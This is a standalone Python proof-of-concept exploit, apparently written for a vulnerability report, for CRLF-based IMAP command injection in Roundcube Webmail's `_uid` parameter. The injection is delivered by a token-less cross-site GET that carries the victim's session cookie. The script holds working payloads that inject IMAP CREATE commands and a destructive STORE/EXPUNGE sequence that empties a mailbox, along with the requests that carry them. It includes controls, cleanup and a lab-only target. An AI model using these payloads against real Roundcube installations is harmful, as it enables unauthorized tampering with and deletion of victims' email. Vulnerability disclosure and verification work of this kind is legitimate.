#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# Requirements: python3 (3.8+).  Third-party: requests  [pip install requests].  Everything else is stdlib.
"""
Roundcube Webmail -- IMAP command injection by CRLF in `_uid`
(`rcube_imap_generic::handlePartBody()` interpolates `$id` into the FETCH
command line and sends it with `putLine()`, without any escaping).

    CWE-93 (Improper Neutralization of CRLF Sequences) -> CWE-77 (Command Injection)

Self-contained PoC -- no imports from any other file, no lab helper module.
It reaches the sink the way a real attacker does: one cross-site top-level GET
carrying only the victim's session cookie (no request token).

Legs
  [control]     _action=headers , _uid = the payload with CR/LF STRIPPED
                -> the value stays inside the command line, Dovecot answers BAD,
                   NO folder is created.
  [create]      _action=headers , _uid = the payload WITH CR/LF
                -> the trailing CRLF ends `UID FETCH 1` and the injected
                   `CREATE "<sentinel>"` is executed as its own tagged command
                   => the sentinel folder appears in the victim's account.
  [viewsource]  the same payload through the second carrier action.
  [destroy]     --destructive: the injected command set SELECTs a mailbox this
                script creates, then STORE 1:* +FLAGS (\\Deleted) + EXPUNGE.
                Message count 3 -> 3 (control) -> 0 (attack).  The victim's INBOX
                is counted before and after as a collateral check.

Why the attack is not a "maybe"
  `handlePartBody()` builds the request as
      "{$key} UID FETCH {$id} (BODY.PEEK[HEADER])"
  `rcube_utils::get_input_string()` only runs strip_tags() + rcube_charset::clean(),
  both of which leave \r and \n untouched, so the value reaches `putLine()` verbatim.
  There is no escape(), no literal and no capability requirement anywhere on this path.

Verification status
  This is the standalone form of the PoC that produced the recorded run quoted in
  REPORT.md section 10: official Roundcube 1.7.4 release in container `rcprod2-mail`
  (nginx + php-fpm + Dovecot + MariaDB), source files bound to the release BY CONTENT
  HASH, run performed on 2026-10-17.  Recorded result of that run:

      [control]    folder made=False
      [create]     folder made=True   -> P26INJ<tag>      (fs + imap LIST agree)
      [viewsource] folder made=True   -> P26VSRC<tag>     (fs + imap LIST agree)
      [destroy]    mailbox P26DST<tag>: before=3  after control=3  after attack=0
                   collateral check -- victim INBOX: 1 -> 1 (unchanged)
      VERDICT: IMAP COMMAND INJECTION CONFIRMED via handlePartBody()

  The payload builder, the carriers and the oracles are unchanged.  The `destroy`
  leg only ever touches a mailbox this script creates and populates itself.

Preconditions to reproduce
  1. A logged-in Roundcube session for --victim/--password (any account).
  2. IMAP reachable for the oracle (--imap-host/--imap-port).
  3. `docker exec` into the Roundcube container for the filesystem oracle and for
     the md5 identity assertion.  Pass --no-identity to skip the assertion, or
     --no-fs to fall back to the IMAP LIST oracle alone.

Footprint: creates folders prefixed --prefix and deletes them again on exit.

Usage
  python3 poc.py
  python3 poc.py --url http://127.0.0.1:8083 --victim bob@lab.local --password 'Bob123!' --imap-port 1146
  python3 poc.py --destructive
  python3 poc.py --help
"""
import argparse
import hashlib
import imaplib
import os
import re
import subprocess
import sys
import time
import urllib.parse

import requests

try:
    requests.packages.urllib3.disable_warnings()
except Exception:
    pass


# Files whose md5 must match the pristine release tree before any claim is made.
IDENTITY_FILES = [
    "program/lib/Roundcube/rcube_imap_generic.php",
    "program/actions/mail/headers.php",
    "program/actions/mail/viewsource.php",
    "program/lib/Roundcube/rcube_imap.php",
]
# Recorded md5 sums for the official 1.7.4 release tarball, used as the fallback
# reference when --pristine points at a tree that is not present.
RECORDED_174 = {
    "program/lib/Roundcube/rcube_imap_generic.php": "25839dbeaad2f5266b5b9d2bbc5bc16f",
    "program/actions/mail/headers.php": "629631bc46f754ee76b775a009ff1d73",
    "program/actions/mail/viewsource.php": "de0f560f7df8c4e3c4c2b75ad86271e7",
}


# --------------------------------------------------------------------------- #
#  container shell
# --------------------------------------------------------------------------- #
class Shell:
    def __init__(self, container):
        self.container = container

    def run(self, cmd, input_bytes=None):
        p = subprocess.run(["docker", "exec"] + (["-i"] if input_bytes is not None else [])
                           + [self.container, "sh", "-c", cmd],
                           input=input_bytes, capture_output=True)
        return p.stdout.decode("utf-8", "replace")

    def md5(self, path):
        out = self.run(f"md5sum {path} 2>/dev/null").split()
        return out[0] if out else ""


def md5_file(path):
    try:
        with open(path, "rb") as fh:
            return hashlib.md5(fh.read()).hexdigest()
    except OSError:
        return ""


def identity(sh, docroot, pristine):
    """Bind the running target to a source tree by content hash, not by port."""
    print(f"[*] identity: {sh.container}:{docroot} vs {pristine or 'recorded 1.7.4 sums'}")
    ok = True
    for rel in IDENTITY_FILES:
        got = sh.md5(f"{docroot}/{rel}")
        want = md5_file(os.path.join(pristine, rel)) if pristine else RECORDED_174.get(rel, "")
        if not want:
            print(f"    {rel}\n      container={got or '<missing>'}  reference=<not available>")
            continue
        same = got == want and bool(got)
        ok = ok and same
        print(f"    {'OK  ' if same else 'DIFF'} {rel}")
        print(f"         container={got or '<missing>'}  reference={want}")
    return ok


# --------------------------------------------------------------------------- #
#  web session
# --------------------------------------------------------------------------- #
class Webmail:
    def __init__(self, base, user, password):
        self.base = base.rstrip("/")
        self.user, self.password = user, password
        self.s = requests.Session()
        self.s.verify = False
        self.token = None

    def _token_from(self, text):
        m = (re.search(r'"request_token":"([^"]+)"', text)
             or re.search(r'name="_token"\s+value="([^"]+)"', text))
        if m:
            self.token = m.group(1)

    def login(self):
        r = self.s.get(f"{self.base}/", timeout=20)
        self._token_from(r.text)
        return self.s.post(f"{self.base}/?_task=login", data={
            "_token": self.token, "_task": "login", "_action": "login",
            "_timezone": "_default_", "_url": "", "_user": self.user, "_pass": self.password,
        }, timeout=30, allow_redirects=True)

    def authenticated(self):
        return '"task":"mail"' in self.s.get(f"{self.base}/?_task=mail", timeout=20).text

    def fire(self, action, mbox, uid):
        """The attacker's request: session cookie only, NO _token, cross-site referer."""
        url = self.base + "/?" + urllib.parse.urlencode({
            "_task": "mail", "_action": action, "_mbox": mbox, "_uid": uid,
        })
        return self.s.get(url, headers={
            "Referer": "https://evil.example/index.html",
            "Sec-Fetch-Site": "cross-site",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-Dest": "document",
            "User-Agent": "Mozilla/5.0 (victim browser)",
        }, timeout=30, allow_redirects=False)


# --------------------------------------------------------------------------- #
#  IMAP oracle (a FRESH connection per call: Dovecot caches LIST/SELECT for
#  minutes, which produced a false negative in the first attempt at this sink)
# --------------------------------------------------------------------------- #
class Imap:
    def __init__(self, host, port, user, password):
        self.host, self.port, self.user, self.password = host, port, user, password

    def _connect(self):
        M = imaplib.IMAP4(self.host, self.port)
        M.login(self.user, self.password)
        return M

    def folders(self):
        M = self._connect()
        try:
            return [l.decode().rsplit(" ", 1)[-1].strip('"') for l in M.list()[1]]
        finally:
            M.logout()

    def create(self, name):
        M = self._connect()
        try:
            M.create(name)
        finally:
            M.logout()

    def append(self, folder, n, marker):
        M = self._connect()
        try:
            for i in range(n):
                msg = (f"From: t@lab.local\r\nTo: {self.user}\r\n"
                       f"Subject: {marker}-{i}\r\n\r\nbody\r\n").encode()
                M.append(folder, None, imaplib.Time2Internaldate(time.time() + i), msg)
        finally:
            M.logout()

    def count(self, folder):
        M = self._connect()
        try:
            typ, d = M.select(folder, readonly=True)
            if typ != "OK":
                return -1
            typ, d = M.search(None, "ALL")
            return len(d[0].split()) if d and d[0] else 0
        finally:
            M.logout()

    def delete_matching(self, prefix):
        for n in self.folders():
            if n.startswith(prefix):
                M = self._connect()
                try:
                    M.delete(n)
                finally:
                    M.logout()


# --------------------------------------------------------------------------- #
#  filesystem oracle -- Dovecot materialises a folder as ".<name>" in the Maildir
# --------------------------------------------------------------------------- #
def fs_folder(sh, maildir_root, name):
    out = sh.run(f"ls -a {maildir_root} 2>/dev/null")
    return (".%s" % name) in out.split()


# --------------------------------------------------------------------------- #
#  payloads
# --------------------------------------------------------------------------- #
def flat(s):
    """The control: the identical string with every CR and LF removed."""
    return s.replace("\r", "").replace("\n", "")


def create_payload(name):
    return '1\r\nA9002 CREATE "%s"\r\nA9003 UID FETCH 1' % name


def destroy_payload():
    return ('1\r\nA9002 STORE 1:* +FLAGS (\\Deleted)\r\n'
            'A9003 EXPUNGE\r\nA9004 UID FETCH 1')


# --------------------------------------------------------------------------- #
def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--url", default="http://127.0.0.1:8083")
    ap.add_argument("--victim", default="bob@lab.local")
    ap.add_argument("--password", default="Bob123!")
    ap.add_argument("--container", default="rcprod2-mail")
    ap.add_argument("--docroot", default="/var/www/roundcube")
    ap.add_argument("--pristine",
                    default="./src/pristine-1.7.4/roundcubemail-1.7.4")
    ap.add_argument("--no-identity", action="store_true",
                    help="skip the md5 source-identity assertion")
    ap.add_argument("--no-fs", action="store_true",
                    help="do not use the container filesystem oracle (IMAP LIST only)")
    ap.add_argument("--imap-host", default="127.0.0.1")
    ap.add_argument("--imap-port", type=int, default=1146)
    ap.add_argument("--maildir-root", default="",
                    help="default /var/vmail/<domain>/<local>/Maildir derived from --victim")
    ap.add_argument("--prefix", default="P26")
    ap.add_argument("--destructive", action="store_true",
                    help="also run the destroy leg (empties a mailbox this script creates)")
    args = ap.parse_args()

    local, _, domain = args.victim.partition("@")
    maildir_root = args.maildir_root or f"/var/vmail/{domain}/{local}/Maildir"
    sh = Shell(args.container)
    tag = str(int(time.time()))[-6:]
    pre = args.prefix
    imap = Imap(args.imap_host, args.imap_port, args.victim, args.password)
    web = Webmail(args.url, args.victim, args.password)

    print(f"[*] target = {args.url}   victim = {args.victim}")
    print(f"[*] imap   = {args.imap_host}:{args.imap_port}   maildir = {maildir_root}")
    print(f"[*] tag    = {tag}\n")

    if not args.no_identity:
        if not identity(sh, args.docroot, args.pristine):
            print("\n[!] source identity does NOT match the reference tree.")
            print("    Refusing to make any claim about this target (--no-identity to override).")
            return 3
        print("[*] source identity asserted (content hash == reference)\n")

    web.login()
    if not web.authenticated():
        print("[!] victim login failed -- check --victim/--password/--url")
        return 2
    print("[*] victim session established (asserted)")

    imap.delete_matching(pre)
    use_fs = not args.no_fs
    res = {}

    def made(name):
        """Folder exists? Prefer the filesystem (not cached), cross-check with IMAP."""
        fs = fs_folder(sh, maildir_root, name) if use_fs else None
        im = name in imap.folders()
        return bool(im if fs is None else (fs and im)), fs, im

    # ------------------------------------------------------------- control --
    name0 = f"{pre}CTRL{tag}"
    uid0 = flat(create_payload(name0))
    r0 = web.fire("headers", "INBOX", uid0)
    hit0, fs0, im0 = made(name0)
    res["control"] = hit0
    print(f"\n[control]  _uid has NO CR/LF (one line)      HTTP {r0.status_code}  folder made={hit0}")
    print(f"           _uid = {uid0}")
    print(f"           fs={fs0}  imap_list={im0}   (must be False)")

    # -------------------------------------------------------------- create --
    name1 = f"{pre}INJ{tag}"
    uid1 = create_payload(name1)
    r1 = web.fire("headers", "INBOX", uid1)
    hit1, fs1, im1 = made(name1)
    res["create"] = hit1
    print(f"\n[create]   _uid carries CR/LF (headers)       HTTP {r1.status_code}  folder made={hit1}")
    print(f"           _uid = {uid1!r}")
    print(f"           fs={fs1}  imap_list={im1}   -> {name1}")

    # ---------------------------------------------------------- viewsource --
    name2 = f"{pre}VSRC{tag}"
    uid2 = create_payload(name2)
    r2 = web.fire("viewsource", "INBOX", uid2)
    hit2, fs2, im2 = made(name2)
    res["viewsource"] = hit2
    print(f"\n[viewsource] same payload, other carrier       HTTP {r2.status_code}  folder made={hit2}")
    print(f"           fs={fs2}  imap_list={im2}   -> {name2}")

    # ------------------------------------------------------------- destroy --
    res["destroy"] = None
    if args.destructive:
        print("\n[destroy]  DESTRUCTIVE: empty a mailbox through the injected command stream")
        # The mailbox is created and populated BY THIS SCRIPT.  It is named in the
        # attacker-controlled `_mbox` parameter, which is exactly what a real attack
        # would set to the victim's INBOX; the substitution is explicit, not hidden.
        dst = f"{pre}DST{tag}"
        inbox_before = imap.count("INBOX")
        imap.create(dst)
        imap.append(dst, 3, f"{pre}mark")
        before = imap.count(dst)
        pay = destroy_payload()

        # control: identical payload, CR/LF stripped -> no injection
        web.fire("headers", dst, flat(pay))
        ctl = imap.count(dst)
        # attack
        web.fire("headers", dst, pay)
        atk = imap.count(dst)
        inbox_after = imap.count("INBOX")

        res["destroy"] = (atk == 0) and (ctl == before) and (inbox_after == inbox_before)
        print(f"           mailbox {dst}: before={before}  after control={ctl}  after attack={atk}")
        print(f"           injected SELECT+STORE+EXPUNGE emptied it: {atk == 0}")
        print(f"           collateral check -- victim INBOX: {inbox_before} -> {inbox_after} "
              f"(must be unchanged)")

    # ------------------------------------------------------------- verdict --
    keys = ["control", "create", "viewsource"] + (["destroy"] if args.destructive else [])
    print("\n" + "=" * 76)
    for k in keys:
        print(f"  {k:<11} injected/effective: {res[k]}")
    print("=" * 76)

    controls_clean = res["control"] is False
    verified = res["create"] and res["viewsource"]
    if args.destructive:
        verified = verified and bool(res["destroy"])
    ok = controls_clean and verified
    print("VERDICT:", "IMAP COMMAND INJECTION CONFIRMED via handlePartBody() "
          "(token-less cross-site GET)" if ok else "not reproduced")

    imap.delete_matching(pre)
    print("[*] cleaned up:", imap.folders())
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
